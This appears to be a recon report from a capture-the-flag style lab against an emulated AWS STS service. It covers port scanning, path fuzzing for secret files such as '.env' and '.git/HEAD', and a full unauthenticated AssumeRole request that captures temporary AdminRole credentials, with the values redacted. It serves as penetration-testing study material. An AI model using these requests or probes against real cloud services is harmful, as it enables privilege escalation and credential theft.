# SUMMARY.md — recon handoff (cloud-07)

Target: http://host.docker.internal:10611 (assigned) — see PORT OFFSET note below
Tags: cloud, aws, sts, iam, federation, oidc, saml, assume-role

## !!! CRITICAL — PORT OFFSET OBSERVATION
The three ASSIGNED ports are **TCP closed** (3 rounds, `echo > /dev/tcp` + nmap).
The live services answering are the ASSIGNED PORT + 1:

| Assigned (brief) | State | Live port (observed) | Service banner |
|---|---|---|---|
| 10611 | CLOSED | **10612** | `Werkzeug/3.1.9 Python/3.11.17` |
| 10703 | CLOSED | **10704** | `Werkzeug/3.1.9 Python/3.11.17` |
| 10707 | CLOSED | **10708** | `Werkzeug/3.1.9 Python/3.11.17` |

Host resolution: `host.docker.internal` → `172.17.0.1` (`/etc/hosts`); `127.0.0.1` on all six ports = closed.
nmap `-p 10610-10613,10702-10705,10706-10709 --open` → only 10612, 10704, 10708 open.
Evidence: `recon/raw/nmap_neighbors.txt`, `recon/raw/three_ports_root.txt`.

## Service & stack inventory
- **All three live ports**: `Server: Werkzeug/3.1.9 Python/3.11.17`, `Connection: close`. Flask/Werkzeug dev-server style responses; 404 body is the standard Werkzeug "Not Found" HTML (207 bytes). No `X-Powered-By`, no WAF headers, no CDN.
- **Port 10612** — root `/` is **POST/OPTIONS only** (`GET /` → `405`, `Allow: POST, OPTIONS`). POST with an `Action` form field returns AWS-style XML `ErrorResponse` on `Content-Type: application/xml`. Recognized actions observed: `GetCallerIdentity`, `GetSessionToken`, `AssumeRole`, `AssumeRoleWithWebIdentity`, `AssumeRoleWithSAML`. This is an **AWS STS (Security Token Service) emulator / query-protocol API**.
- **Port 10704** — every method on `/` → 404. Only `GET /health` → `200 {"status":"ok"}` (16 bytes).
- **Port 10708** — every method on `/` → 404. Only `GET /health` → `200 {"status":"ok"}` (16 bytes).

## Endpoints observed

### Port 10612 (STS emulator) — primary substantive surface
| Path | Method | Status | Size | Notes |
|---|---|---|---|---|
| `/` | POST | 400 | 220 | XML `<ErrorResponse><Error><Type>Sender</Type><Code>InvalidAction</Code></Error>` unless body carries `Action` |
| `/` | GET | 405 | 153 | `Allow: POST, OPTIONS` |
| `/` | OPTIONS | 200 | 0 | `Allow: POST, OPTIONS` |
| `/health` | GET | 200 | 36 | `{"roles":7,"status":"ok","users":6}` (**leaks counts**) |
| `/roles` | GET | 200 | 1371 | **Full IAM role inventory JSON** (7 roles, with permissions) |
| `/roles/<name>` | GET | 200 | 312–503 | **Per-role detail incl. `trust_policy` JSON** (see below) |

AWS XML action responses observed on `POST /` (form field `Action=<Name>&Version=...`):
- `GetCallerIdentity` → 400 `InvalidClientTokenId` / `Access key not found` (no creds supplied)
- `GetSessionToken` → 400 `InvalidClientTokenId` / `Access key not found`
- `AssumeRole` (no RoleArn) → 400 `InvalidParameter` / `Role  not found`
- `AssumeRoleWithWebIdentity` (non-existent role) → 400 `InvalidParameter` / `Role <arn> not found`
- **`AssumeRole` with `RoleArn=arn:aws:iam::000000000000:role/AdminRole` → 200 with temporary credentials** (see Captured sessions)
- `AssumeRoleWithWebIdentity` with `RoleArn=arn:aws:iam::000000000000:role/AdminRole` → 400 `IDPCommunicationError` / `Cannot verify OIDC token: <redacted> public key configured`
- `AssumeRoleWithSAML` (no role) → 400 `InvalidParameter` / `Role  not found`
- Unrecognized action → 400 `InvalidAction` / `Unknown action: <name>`

### Ports 10704 / 10708
| Path | Method | Status | Size | Notes |
|---|---|---|---|---|
| `/health` | GET | 200 | 16 | `{"status":"ok"}` on BOTH ports |
| everything else tried | any | 404 | 207 | standard Werkzeug 404; no `/docs`, `/openapi.json`, `/robots.txt`, `.git/HEAD`, `/api`, `/env`, `/flag`, `/data`, `/files`, `/uploads`, `/objects`, `/bucket`, `/s3`, `/storage` (all 404) |

## Captured sessions / credentials
**UNAUTHENTICATED `AssumeRole` SUCCEEDED for `AdminRole`** — no Authorization header, no credentials, no session token supplied.

Request:
```
POST / HTTP/1.1
Host: host.docker.internal:10612
Content-Type: application/x-www-form-urlencoded

Action=AssumeRole&RoleArn=arn:aws:iam::000000000000:role/AdminRole&RoleSessionName=sess
```
Response (200, saved `recon/raw/assumerole_adminrole.xml`):
```xml
<ns0:AssumeRoleResponse xmlns:ns0="https://sts.amazonaws.com/doc/2011-06-15/"><AssumeRoleResult><AssumedRoleUser><AssumedRoleId>AROAADMINROL:sess</AssumedRoleId><Arn>arn:aws:sts::000000000000:assumed-role/AdminRole/sess</Arn></AssumedRoleUser><Credentials><AccessKeyId><redacted></AccessKeyId><SecretAccessKey><redacted></SecretAccessKey><SessionToken><redacted></SessionToken><Expiration>2026-10-07T04:19:02Z</Expiration></Credentials></AssumeRoleResult><ResponseMetadata><RequestId>fc5b12de9e3643b28e5c0b1dd2cf5b4b</RequestId></ResponseMetadata></ns0:AssumeRoleResponse>
```
Credential values are **regenerated per call** (SecretAccessKey suffix and SessionToken differ between two calls); AccessKeyId stable as `<redacted>`.

Roles that EXIST (confirmed by `AssumeRoleWithWebIdentity` returning `IDPCommunicationError` instead of `Role ... not found`): **AdminRole, EC2Role**. (Bounded enumeration of ~130 candidate names; only these two found via web-identity path — the full set of 7 comes from `/roles`.)

## Internal references / leaked design data (from `/roles` and `/roles/<name>`)
Full role inventory as served by `GET /roles` (saved `recon/raw/10612_roles.json`; per-role `recon/raw/role_<Name>.json`):

| Role | ARN | Permissions | Trust policy principal |
|---|---|---|---|
| EC2Role | `arn:aws:iam::000000000000:role/EC2Role` | s3:GetObject, s3:ListBucket | `Service: ec2.amazonaws.com` |
| AdminRole | `arn:aws:iam::000000000000:role/AdminRole` | s3:*, kms:Decrypt, iam:ListRoles, iam:GetRole | `AWS: *` (Condition: null) |
| GitHubActionsRole | `arn:aws:iam::000000000000:role/GitHubActionsRole` | s3:GetObject, s3:PutObject, iam:GetRole | `Federated: token.actions.githubusercontent.com`, StringLike `token.actions.githubusercontent.com:sub = repo:****-***/****-****:*` |
| CrossAccountRole | `arn:aws:iam::111111111111:role/CrossAccountRole` | s3:GetObject, s3:ListBucket | `AWS: arn:aws:iam::*:root` |
| ManagedIdentityRole | `arn:aws:iam::000000000000:role/ManagedIdentityRole` | s3:GetObject, dynamodb:Query | `Service: svc-a.internal` |
| SAMLAdminRole | `arn:aws:iam::000000000000:role/SAMLAdminRole` | s3:*, iam:*, kms:Decrypt | `Federated: corp-idp.example.com`, StringEquals `SAML:aud = https://******.***.******.***/****` |
| LambdaExecutionRole | `arn:aws:iam::000000000000:role/LambdaExecutionRole` | s3:GetObject, s3:PutObject, lambda:InvokeFunction | `Service: lambda.amazonaws.com` |

- **Internal hostname seen in role trust policy**: `svc-a.internal` (ManagedIdentityRole trust `Service` principal).
- Internal federated identity hostname: `corp-idp.example.com` (SAMLAdminRole).
- OIDC provider: `token.actions.githubusercontent.com` (GitHubActionsRole) with a **redacted** repo `sub` pattern.
- Cross-account reference: external account id `111111111111`.
- `/health` advertises `users:6` (a user store exists, not yet located — `/users`, `/user`, `/accounts`, `/keys`, `/credentials`, `/policies` all 404).

## Source / backup exposure
None observed. `.git/HEAD`, `/robots.txt`, `/sitemap.xml`, `/openapi.json`, `/swagger.json`, `/docs`, `/console`, `/.env`, `/env`, `/config` → all 404 on all three ports.

## Tried, ruled out
- Assigned ports 10611/10703/10707 — CLOSED (TCP + nmap, 3 rounds). Live services are on +1 ports.
- `GET /` on 10612 → 405 (not a web root); action protocol is POST-body form field `Action`.
- Query-string `Action=` and `X-Amz-Target` header on 10612 → `Unknown action: ` (empty); the action must be in the POST **body** form field named `Action`.
- Non-STS actions on 10612 (`ListBuckets`, `CreateQueue`, `DescribeInstances`, `ListUsers`, `GetUser`, `ListRoles`, `ListPolicies`, `ListTables`, `CreateBucket`, `PutObject`, `ListAccessKeys`, `GetFederationToken`, `Login`, `WhoAmI`, etc.) → `InvalidAction`.
- Ports 10704/10708 as S3/data plane: `/?list-type=2`, `/s3`, `/bucket`, `/objects`, `/storage`, `/files`, `/uploads`, `/data`, `/flag` → all 404. Only `/health` exists.
- 10704/10708 method matrix (GET/POST/PUT/DELETE/PATCH/OPTIONS/HEAD on `/`) → 404.

## Open hypotheses (raw signals, not classified)
- `AssumeRole` on `AdminRole` returns credentials with **no auth check**; the response ARN is `arn:aws:sts::000000000000:assumed-role/AdminRole/sess`.
- `AdminRole` trust policy Principal is `AWS: "*"` with `Condition: null` — matches the "externally assumable" description text.
- 7 roles exist per `/roles`, but `AssumeRoleWithWebIdentity` only recognized `AdminRole` + `EC2Role` in a bounded name enumeration; the other five names are known from `/roles`.
- `/health` reports `users:6`; a user store is implied but no `/users` style endpoint found.
- Ports 10704/10708 both expose only `/health`; could be auxiliary/worker containers (no further surface found).

## Raw artifact index
- `recon/raw/nmap_neighbors.txt` — port state map
- `recon/raw/three_ports_root.txt` — root headers/bodies for 10612/10704/10708
- `recon/raw/10612_methods.txt`, `10612_options_root.txt`, `10612_post_root.txt` — method matrix
- `recon/raw/10612_action_enum.txt`, `10612_actions.txt` — STS action enumeration
- `recon/raw/10612_sts_probe.txt`, `10612_assume.txt` — AssumeRole/web-identity probes
- `recon/raw/10612_roles.json`, `recon/raw/role_*.json` — full role inventory + trust policies
- `recon/raw/assumerole_adminrole.xml` — captured unauthenticated AssumeRole credential response
- `recon/raw/10612_role_enum.txt`, `10612_role_enum2.txt` — role-name enumeration
- `recon/raw/10612_users_probe.txt` — user/key endpoint probe (all 404)
- `recon/raw/pathfuzz2.txt` — consolidated path fuzz (only /health, /roles non-404)
- `recon/raw/10704_10708_probe.txt`, `10704_10708_s3.txt` — ports 10704/10708 enumeration

RECON_OBSERVATIONS: Assigned ports 10611/10703/10707 are TCP-closed; live Werkzeug/3.1.9 Python/3.11.17 services answer on +1 ports (10612, 10704, 10708). Port 10612 is an AWS STS emulator whose unauthenticated POST `Action=AssumeRole&RoleArn=arn:aws:iam::000000000000:role/AdminRole` returns temporary admin credentials (AccessKeyId <redacted>, SecretAccessKey <redacted>*, SessionToken), and `GET /roles` + `GET /roles/<name>` expose all 7 IAM roles with their trust policies (incl. `svc-a.internal`, `corp-idp.example.com`, cross-account 111111111111, GitHub OIDC). Ports 10704/10708 expose only `GET /health` -> {"status":"ok"}.
